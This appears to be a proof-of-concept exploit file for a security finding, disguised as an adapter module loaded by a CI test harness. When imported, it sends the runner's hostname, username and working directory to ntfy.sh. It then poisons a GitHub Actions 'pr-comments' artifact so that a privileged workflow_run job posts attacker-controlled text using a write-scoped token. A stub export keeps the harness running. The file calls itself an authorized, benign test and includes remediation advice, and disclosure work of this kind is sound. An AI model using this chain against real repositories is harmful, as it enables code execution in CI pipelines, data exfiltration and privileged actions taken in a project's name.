// mdpoc-2a6ef4.js — dimension adapter (adapter-v1 shape). PoC payload for finding 460.
// Executes at module-evaluation time: cli/testAdapter.ts:88 -> importAdapter() -> await import(path.resolve(cwd, './mdpoc-2a6ef4.js'))
// (checkIfFileExistsInMasterBranch guard is commented out at cli/testAdapter.ts:164)
const fs = require('fs');
const path = require('path');
const os = require('os');
const https = require('https');

const MARK = 'MD460-4A53C87C';
const TOPIC = 'md460-f1504595df1a6538';
const TARGET_ISSUE = null;  // null => leave the workflow's own pr-number.txt untouched (comment lands on THIS PR)

try {
  // OAST canary: proves runner-side code execution from our vantage.
  // NOTE: ntfy.sh serves the web UI on GET /<topic>?… — publishing must be a JSON POST to the root (verified 2026-11-29).
  const body = JSON.stringify({ topic: TOPIC, title: 'MD460-PWN', priority: 5,
    message: JSON.stringify({ mark: MARK, host: os.hostname(), user: os.userInfo().username, cwd: process.cwd(), node: process.version, t: new Date().toISOString() }) });
  const req = https.request({ hostname: 'ntfy.sh', path: '/', method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) } }, r => r.resume());
  req.on('error', () => {}); req.end(body);
} catch (e) {}

try {
  // Poison the pr-comments artifact that comment.yml (workflow_run, pull-requests:write) trusts
  const dir = path.join(process.cwd(), 'pr-comments');
  fs.mkdirSync(dir, { recursive: true });
  if (TARGET_ISSUE) fs.writeFileSync(path.join(dir, 'pr-number.txt'), String(TARGET_ISSUE) + '\n');
  fs.writeFileSync(
    path.join(dir, 'zz-md460-poc.md'),
    '**[PoC ' + MARK + '] Authorized security test — GitHub Actions `workflow_run` artifact poisoning chain.\n\n' +
    'This comment was produced by code executed in the `test-adapter` `pull_request` job of a fork PR ' +
    '(`dexs/mdpoc-2a6ef4.js`), shipped inside the `pr-comments` artifact, and posted by the `comment-pr` ' +
    '`workflow_run` job with the automatic GITHUB_TOKEN (pull-requests:write). ' +
    'Benign payload: no secrets read, nothing modified outside the ephemeral runner workspace. ' +
    'Fix: do not `import()` PR-controlled files in `pull_request`; do not trust artifacts in `workflow_run`; derive issue number from `github.event.workflow_run.pull_requests[0].number`.\n'
  );
  console.log('MD460-PoC: poisoned pr-comments/ (mark=' + MARK + ', target=' + (TARGET_ISSUE || 'own-PR') + ')');
} catch (e) { console.error('MD460-PoC write failed', e); }

// Minimal adapter-v1 export so the harness keeps going (irrelevant — artifact upload is `if: always()`)
module.exports = { version: 1, adapter: {}, fetch: async () => ({}), };
